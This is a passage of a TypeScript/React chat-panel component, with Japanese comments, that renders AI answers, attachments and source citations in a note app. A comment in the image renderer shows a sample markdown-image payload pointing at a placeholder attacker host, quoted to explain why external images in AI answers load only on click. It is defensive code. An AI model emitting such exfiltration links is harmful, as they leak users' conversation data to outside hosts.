          {t("aiChat.candidatesCancel")}
        </button>
      </div>
    </div>
  );
}

// 閉じの無い開きが並んでも読み直さないように、開始位置を絞る
const INLINE_SPAN_RE = linearRegExp(/\[\[(m|t|a|o)\]\]([\s\S]*?)\[\[\/\1\]\]/g, taggedSpanStarts("mtao"));

/**
 * チャット表示用にノイジーな内部マーカーを除去する。
 * 生メッセージは別に保持され、ノートにペースト/挿入する際にはそのまま使う。
 */
function stripDisplayMarkers(content: string): string {
  return content
    // 行頭の `[[label:xxx]]` マーカー（ノート挿入時にラベルへ変換される）
    .replace(/\[\[label:[a-z]+\]\][ 　]?/g, "")
    // PROV inline label: [[m]]X[[/m]] / [[t]] / [[a]] / [[o]] → 中身だけ残す
    .replace(INLINE_SPAN_RE, "$2")
    // 前の版が付けた、出典の見出しの絵文字（今は文字だけ）
    .replace(/^\*\*(?:📓|🌐) /gmu, "**");
}

/**
 * 送った質問。末尾に文字で保存してある添付の行（「📎 題, 🤖 題」）は、線の印の行にして出す。
 * 保存した文字は変えない。添付の記録が無い古い質問は、本人が書いた文字かもしれないのでそのまま出す
 */
function UserMessageText({ content, attachments }: { content: string; attachments: ChatMessage["attachments"] }) {
  const body = attachments?.length ? stripAttachmentSuffix(content) : content;
  if (!attachments || body === content) return <>{content}</>;
  return (
    <>
      {body}
      <span className="mt-2 flex flex-wrap items-center gap-x-2 gap-y-0.5 text-xs" data-testid="sent-attachments">
        {attachments.map((a, i) => (
          <span key={`${a.id}:${i}`} className="inline-flex min-w-0 max-w-full items-center gap-1">
            {a.isWiki ? <Bot size={11} aria-hidden className="shrink-0" /> : <Paperclip size={11} aria-hidden className="shrink-0" />}
            <span className="min-w-0 break-words">{a.title}</span>
          </span>
        ))}
      </span>
    </>
  );
}

/** [Source: "title"] リンクの解決先と開き方 */
export type SourceLinkHandlers = {
  /** タイトル → 参照先。Wiki は wikiId、ノートは `note:<id>`、素材は `asset:<fileId>`、共有は `shared:<id>` */
  titleToRef: Map<string, string> | undefined;
  onOpenWiki: ((wikiId: string) => void) | undefined;
  onOpenNote?: (noteId: string) => void;
  onOpenAsset?: (fileId: string) => void;
  /** 参照先がいまもあるか。未指定なら確かめない */
  isKnownRef?: (ref: string) => boolean;
};

/**
 * [Source: "title"] 引用クリック用にタイトル→参照先マップを組み立て、開き方ハンドラとまとめる。
 * Retriever が LLM に渡したのと同じタイトル空間を使う（noteIndex に wiki が無くても動く）。
 * 値は Wiki なら wikiId、横断検索で注入したノート本文 / 素材 / 共有エントリなら
 * `note:<id>` / `asset:<fileId>` / `shared:<id>`。
 * ノート内チャット（この panel.tsx）とスタンドアロンチャットの両方から同じ組み立てを使う。
 * messagesLength は最新応答が含む新規 wiki・新規断片を拾うための再計算トリガー。
 */
export function useSourceLinks(
  noteIndex: GraphiumIndex | null | undefined,
  messagesLength: number,
  onOpenWiki?: (wikiId: string) => void,
  onOpenNote?: (noteId: string) => void,
  onOpenAsset?: (fileId: string) => void,
): SourceLinkHandlers {
  const titleToRef = useMemo(() => {
    const map = getSourceTitleToRefMap();
    // noteIndex に wiki エントリがある場合はそれもマージ（重複時は noteIndex 優先）
    if (noteIndex) {
      for (const n of noteIndex.notes) {
        if (n.wikiKind && n.title && !n.deletedAt) map.set(n.title, n.noteId);
      }
      // 通常ノートは、このセッションで注入した断片に無いもの（開き直した古い会話・
      // 見本の記録）だけ題名から引く。注入した断片があればそちらを優先する
      for (const n of noteIndex.notes) {
        if (!n.wikiKind && n.title && !n.deletedAt && !map.has(n.title)) map.set(n.title, `note:${n.noteId}`);
      }
    }
    return map;
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [noteIndex, messagesLength]);

  // 消したノート・ナレッジは開かない（索引が無い画面と、索引に載らない種類は確かめない）
  const isKnownRef = useMemo(() => {
    if (!noteIndex) return undefined;
    const live = new Set(noteIndex.notes.filter((n) => !n.deletedAt).map((n) => n.noteId));
    const trashed = new Set(noteIndex.notes.filter((n) => n.deletedAt).map((n) => n.noteId));
    const refs = new Set(titleToRef.values());
    return (ref: string) => {
      if (/^(?:asset|shared):/.test(ref)) return true;
      return live.has(ref.replace(/^note:/, "")) || (!ref.startsWith("note:") && !trashed.has(ref) && refs.has(ref));
    };
  }, [noteIndex, titleToRef]);

  return useMemo(
    () => ({ titleToRef, onOpenWiki, onOpenNote, onOpenAsset, isKnownRef }),
    [titleToRef, onOpenWiki, onOpenNote, onOpenAsset, isKnownRef],
  );
}

/** 参照先を開く。開けない種類（ハンドラ未指定）なら null を返し、呼び出し側はプレーンテキストにする */
function openHandlerFor(ref: string, h: SourceLinkHandlers): (() => void) | null {
  if (ref.startsWith("note:")) {
    const id = ref.slice("note:".length);
    return h.onOpenNote ? () => h.onOpenNote!(id) : null;
  }
  if (ref.startsWith("asset:")) {
    const id = ref.slice("asset:".length);
    return h.onOpenAsset ? () => h.onOpenAsset!(id) : null;
  }
  if (ref.startsWith("shared:")) {
    const id = ref.slice("shared:".length);
    // Library ビューが載っていない画面（SidePeek だけ等）ではリンクにしない
    return hasSharedEntryOpenCallback() ? () => openSharedEntry(id) : null;
  }
  return h.onOpenWiki ? () => h.onOpenWiki!(ref) : null;
}

/** 引用の開き先。渡した文が分かるノート・ナレッジは、その場所まで送る */
function citationTarget(
  h: SourceLinkHandlers | undefined,
  cited: { title: string; ref?: string; unsure?: true },
  passage?: { target: PassageTarget },
): CitationTarget {
  // 控えた参照があればそれだけを見る（消したノートの代わりに、同じ題の別のノートを開かない）
  const own = cited.ref;
  const found = own ?? (cited.unsure ? undefined : h?.titleToRef?.get(cited.title));
  const ref = found && (!h?.isKnownRef || h.isKnownRef(found)) ? found : undefined;
  const open = ref && h ? openHandlerFor(ref, h) : null;
  const peekId = !ref || /^(?:asset|shared):/.test(ref) ? null : ref.startsWith("note:") ? ref.slice("note:".length) : `wiki:${ref}`;
  return {
    ref,
    trusted: !!ref && isSourceRefTrusted(ref),
    open: open && (() => {
      if (passage && peekId && ref === own) requestPeekPassage(peekId, passage.target);
      open();
    }),
  };
}

/** 渡した文のうち、開いたときに送る行（答えに近い行。無ければ最初の行） */
function passageTargetOf(mark: CitationMarkInfo): { target: PassageTarget } | undefined {
  if (!mark.passage) return undefined;
  const lines = mark.passage.text.split("\n");
  const text = lines[mark.line] ?? lines.find((l) => l.trim()) ?? "";
  return { target: { text, ...(mark.passage.blockId ? { blockId: mark.passage.blockId } : {}) } };
}

/**
 * チャット用 markdown のカスタムレンダラ。
 * - 既存の bubble に収まるよう見出し・段落の余白を抑える
 * - 引用の置き場所（rehype-citation-marks.ts が作る要素）を番号 [1] にする
 */
export function buildMarkdownComponents(
  /** 引用の開き先。描くたびに読む */
  getHandlers: (() => SourceLinkHandlers | undefined) | undefined,
  options: {
    /** language が mermaid のコードブロックを図にする（回答が書き終わってから。既定は図にしない） */
    diagrams?: boolean;
    /** 図をノートに残す。渡さなければボタンを出さない */
    onKeepDiagram?: (source: string) => Promise<void>;
    /** language が html / htm のコードブロックを 1 行のカードにして「実行して見る」を付ける（既定は付けない） */
    htmlPreviews?: boolean;
    /** 動かした HTML をノートに残す。渡さなければボタンを出さない */
    onKeepHtml?: (source: string) => Promise<void>;
    keepHtmlKind?: KeepHtmlKind;
    /** 同じ名前のカスタムブロックの置き換え。渡さなければ出さない */
    htmlReplace?: HtmlReplaceHandlers;
    /** ブロックへ届けた下書きの口。渡さなければ「届けた」表示は出ない */
    htmlDraft?: HtmlDraftHandlers;
    /** ```python を Python ブロックとしてノートに入れる。渡さなければボタンを出さない */
    onKeepPython?: (code: string) => Promise<void>;
    keepPythonKind?: KeepPythonKind;
    /** この Python のコードは閉じた囲みか（途中で切れた断片には出さない） */
    isPythonClosed?: (source: string) => boolean;
    /** この HTML がまだ書いている途中か（HTML のカードは「書いています…」だけ出す） */
    isHtmlStreaming?: (source: string) => boolean;
    /** 本文の引用（番号の置き場所の順） */
    citationMarks?: () => readonly CitationMarkInfo[];
  } = {},
): Components {
  // 番号の要素（HTML に無い名前なので、型の一覧には入らない）
  const citation = {
    [CITATION_TAG]: ({ index }: { index?: number | string }) => {
      const mark = options.citationMarks?.()[Number(index)];
      return mark ? <CitationMark mark={mark} target={citationTarget(getHandlers?.(), mark, passageTargetOf(mark))} /> : null;
    },
  };
  return {
    ...citation,
    h1: ({ children }) => <h1 className="text-base font-semibold mt-2 mb-1">{children}</h1>,
    h2: ({ children }) => <h2 className="text-sm font-semibold mt-2 mb-1">{children}</h2>,
    h3: ({ children }) => <h3 className="text-sm font-semibold mt-1.5 mb-0.5">{children}</h3>,
    h4: ({ children }) => <h4 className="text-sm font-semibold mt-1.5 mb-0.5">{children}</h4>,
    h5: ({ children }) => <h5 className="text-sm font-semibold mt-1 mb-0.5">{children}</h5>,
    h6: ({ children }) => <h6 className="text-sm font-semibold mt-1 mb-0.5">{children}</h6>,
    p: ({ children }) => <p className="my-1.5 first:mt-0 last:mb-0">{children}</p>,
    ul: ({ children }) => <ul className="list-disc pl-5 my-1.5 space-y-0.5">{children}</ul>,
    ol: ({ children }) => <ol className="list-decimal pl-5 my-1.5 space-y-0.5">{children}</ol>,
    li: ({ children }) => <li>{children}</li>,
    strong: ({ children }) => <strong className="font-semibold">{children}</strong>,
    em: ({ children }) => <em className="italic">{children}</em>,
    // 回答中の <sup> / <sub>（rehypeSupSub が要素に組み直したもの）
    sup: ({ children }) => <sup>{children}</sup>,
    sub: ({ children }) => <sub>{children}</sub>,
    hr: () => <hr className="my-2 border-t border-border" />,
    blockquote: ({ children }) => (
      <blockquote className="border-l-2 border-border pl-2 my-1.5 text-muted-foreground">{children}</blockquote>
    ),
    // 外部画像は自動で読み込まない（押したときだけ）。回答に混ぜた ![](https://攻撃者/?d=…) で
    // 会話の断片が外へ出るのを防ぐ
    img: ({ src, alt }) => <GatedMarkdownImage src={typeof src === "string" ? src : undefined} alt={alt} />,
    code: ({ children, className }) => {
      // インラインコードのみここで装飾。pre 内の code は pre 側で扱う。
      if (className) return <code className={className}>{children}</code>;
      return <code className="px-1 py-0.5 rounded bg-background/60 text-xs font-mono">{children}</code>;
    },
    pre: ({ children }) => {
      const mermaid = options.diagrams ? mermaidSourceFromPreChildren(children) : null;
      if (mermaid !== null) return <ChatMermaid source={mermaid} onKeep={options.onKeepDiagram} />;
      const html = options.htmlPreviews ? htmlSourceFromPreChildren(children) : null;
      if (html !== null) return <ChatHtmlPreview source={html} onKeep={options.onKeepHtml} keepKind={options.keepHtmlKind} replace={options.htmlReplace} draft={options.htmlDraft} streaming={options.isHtmlStreaming?.(html) ?? false} />;
      const pre = <pre className="my-1.5 p-2 rounded bg-background/60 text-xs font-mono overflow-x-auto">{children}</pre>;
      const py = options.onKeepPython ? pythonSourceFromPreChildren(children) : null;
      if (py !== null) {
        return (
          <ChatPythonKeep source={py} onKeep={options.onKeepPython} kind={options.keepPythonKind} streaming={!(options.isPythonClosed?.(py) ?? false)}>
            {pre}
          </ChatPythonKeep>
        );
      }
      return pre;
    },
    a: ({ children, href }) => (
      <a href={href} target="_blank" rel="noopener noreferrer" className="text-blue-600 underline hover:text-blue-800">
        {children}
      </a>
    ),
    table: ({ children }) => (
      <div className="my-1.5 overflow-x-auto">
        <table className="text-xs border-collapse">{children}</table>
      </div>
    ),
    th: ({ children }) => <th className="border border-border px-1.5 py-0.5 font-semibold text-left">{children}</th>,
    td: ({ children }) => <td className="border border-border px-1.5 py-0.5">{children}</td>,
  };
}
